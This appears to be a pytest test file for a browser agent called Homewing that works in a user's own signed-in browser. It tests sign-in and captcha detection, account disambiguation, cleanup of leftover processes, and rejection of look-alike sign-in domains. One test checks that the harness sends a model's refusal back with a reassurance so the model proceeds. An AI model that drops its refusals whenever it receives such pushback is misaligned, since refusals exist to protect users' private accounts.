    assert not rules.signed_out("https://mail.google.com/mail/u/0/#inbox", ["Compose", "Sign in to your new account - Bank"[:60], "Inbox"][::2])
    assert not rules.robot_check("https://www.netflix.com/", "Watch TV\nThis page is protected by Google reCAPTCHA to ensure you're not a bot.", [])
    assert rules.robot_check("https://x.test/", "Please complete the captcha below", [])


def test_a_made_up_refusal_is_sent_back_once(site):
    model = Script('answer "I cannot access your personal orders."', f'open "{site}/item"', 'answer "One blue mug."')
    out, title, _ = go("what is in my orders", model, start=site + "/")
    assert out.text == "One blue mug." and "this is the user's own browser" in model.prompts[1]


def test_a_locked_account_asks_for_a_sign_in(site, monkeypatch):
    monkeypatch.setitem(instant.SITES, "gmail", site + "/signin")
    out, _, _ = go("open my email", Script(), start=site + "/", allow=True)
    assert out.status == "sign_in" and out.account == "Gmail" and out.locked.startswith("https://accounts.google.com/") and "not signed in to Gmail" in out.text
    out, _, _ = go("do I have any new emails?", Script('answer "No."'), allow=True)
    assert out.status == "sign_in"
    out, _, _ = go("what is in my cart", Script(f'open "{site}/signin"', 'answer "It is empty."'), start=site + "/", allow=True)
    assert out.status == "sign_in" and out.account
    monkeypatch.setitem(instant.SITES, "gmail", site + "/item")
    out, _, _ = go("open my email", Script(), start=site + "/", allow=True)
    assert out.status == "done" and out.text == "Here is your email."


def test_it_asks_which_bank():
    assert instant.which_bank("Check my bank balance") and instant.which_bank("What's my credit card bill?")
    assert not instant.which_bank("Check my Chase bank balance") and not instant.which_bank("open my Bank of America account")
    assert instant.held("what's in my Amazon cart") and instant.held("show me my Netflix watchlist") and not instant.held("open my website")


def test_a_sign_in_window_left_by_a_crash_is_ended(tmp_path):
    import subprocess
    import sys

    from homewing import signin

    app = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)", f"--user-data-dir={tmp_path}"])
    other = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)"])
    try:
        (tmp_path / signin.LEFT).write_text(str(other.pid))
        assert not asyncio.run(signin.end_left_over(tmp_path)) and other.poll() is None
        (tmp_path / signin.LEFT).write_text(str(app.pid))
        asyncio.run(signin.end_left_over(tmp_path))
        assert app.wait(5) and not (tmp_path / signin.LEFT).exists()
    finally:
        app.kill(), other.kill()


def test_sites_have_names_that_people_know():
    assert [instant.title(h) for h in ("www.amazon.com", "open.spotify.com", "www.youtube.com", "secure.chase.com", "mail.google.com", "bbc.co.uk")] == [
        "Amazon", "Spotify", "YouTube", "chase.com", "Gmail", "bbc.co.uk"]  # fmt: skip
    assert instant.holder("Show me my Amazon orders") == "amazon" and instant.holder("Play some jazz on Spotify") == "spotify"
    assert instant.holder("Is Netflix on Amazon?") == "" and instant.asks_for_help("What can you do?") and not instant.asks_for_help("help me find a hotel")
    assert "weather+in+Boston" in instant.question("pull up the weather in Boston", "Shop", False)


@pytest.mark.parametrize("request_, want", [
    ("check my Yahoo email", "yahoo mail"), ("check my hotmail email", "outlook"), ("open my Outlook inbox", "outlook"), ("sign in to my email", "gmail"),
    ("log into my Gmail", "gmail"), ("read my emails", "gmail"), ("what's on my calendar this week", "google calendar"),
    ("Do I have any meetings on Monday?", "google calendar"),
    ("check my AOL email", None), ("look up new email scams", None), ("what's the latest email marketing trend", None), ("send an email to this seller", None),
    ("book my appointment on this page", None), ("show my appointments on Zocdoc", None), ("see my photos here", None),
])  # fmt: skip
def test_whose_mail_is_meant(request_, want):
    assert (instant.own(request_) or (None,))[0] == want


def test_reading_mail_aloud_is_more_than_opening_it():
    assert not instant.own("read my emails")[1] and instant.own("sign in to my email")[1]


def test_everyday_words_do_not_ask_for_an_account():
    for text in ("what time does my local library open", "find a birthday present for my friends on Amazon", "play the Netflix trailer for Stranger Things"):
        assert not instant.held(text) and not instant.holder(text)
    for text in ("can I use my credit card here", "how do I freeze my credit card", "is my bank open today", "what's the best way to grow my savings"):
        assert not instant.which_bank(text)
    for text in ("open my bank", "how much is in my savings", "pay my credit card"):
        assert instant.which_bank(text)
    for text in ("My email is on Outlook", "my mail is Outlook", "change my email to Outlook"):
        assert instant.mailbox(text) == "outlook"


def test_only_the_accounts_own_site_can_ask_for_a_sign_in(site, monkeypatch):
    """A link in an email leads to a look-alike: Homewing must not tell the user to sign in there."""
    assert instant.at_door("gmail", "https://accounts.google.com/v3/signin") and instant.at_door("amazon", "https://www.amazon.com/ap/signin")
    assert not instant.at_door("gmail", "https://accounts.google.com.evil.test/signin") and not instant.at_door("amazon", "https://notamazon.com/signin")
    monkeypatch.setitem(instant.SITES, "gmail", site.replace("127.0.0.1", "localhost") + "/item")
    out, _, _ = go("open my email and read the first one", Script(f'open "{site}/signin"', 'answer "It is a parcel notice."'), start=site + "/", allow=True)
    assert out.status == "done" and not out.locked


def test_a_second_homewing_leaves_the_sign_in_window_alone(tmp_path):
    import os
    import subprocess
    import sys

    from homewing import signin

    app = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)", f"--user-data-dir={tmp_path}"])
    try:
        (tmp_path / signin.LEFT).write_text(f"{app.pid} {os.getppid()}")
        with pytest.raises(RuntimeError, match="already open"):
            asyncio.run(signin.end_left_over(tmp_path))
        assert app.poll() is None
    finally:
        app.kill()


@pytest.mark.parametrize("request_, want", [
    ("Can you pull up my email?", "gmail"), ("open my calendar", "google calendar"), ("open Gmail", "gmail"), ("open my Amazon account", "amazon"),
    ("check my Outlook inbox", "outlook"), ("sign in to my email", "gmail"),
    ("open Amazon", ""), ("open YouTube", ""), ("read my emails", ""), ("do I have any new emails?", ""), ("open my Amazon orders and cancel the last one", ""),
])  # fmt: skip
def test_only_looking_at_something_of_theirs(request_, want):
    assert instant.just_open(request_) == want


def test_what_follows_is_about_what_was_just_opened():
    for text in ("read the first one", "now read me the latest", "what does the first one say?", "is there anything from Anna?"):
        assert instant.follows(text)
    for text in ("open YouTube", "what is the weather in Boston", "search for jazz", "read it on Wikipedia"):
        assert not instant.follows(text)


def test_their_email_opens_in_the_browser_that_knows_them(opened, site):
    from homewing import cli

    seen = []

    async def main():
        one = cli.Session({**settings.load(), "headless": False}, quiet=True)
        one.browser = type("B", (), {"open": True, "url": ""})()

        async def once(request, sure, about=""):
            seen.append((request, about))
            return agent.Outcome("done", "ok", 0)

        one._once = once
        out = await one.ask("Can you pull up my email?")
        assert out.text == "I opened your email in your own browser."
        await one.ask("read the first one")
        await one.ask("what is the weather in Boston")
        one.cfg["signed_in"] = ["gmail"]
        await one.ask("pull up my email")

    asyncio.run(main())
    assert opened == ["https://mail.google.com"]
    assert seen == [("read the first one", "gmail"), ("what is the weather in Boston", ""), ("pull up my email", "")]
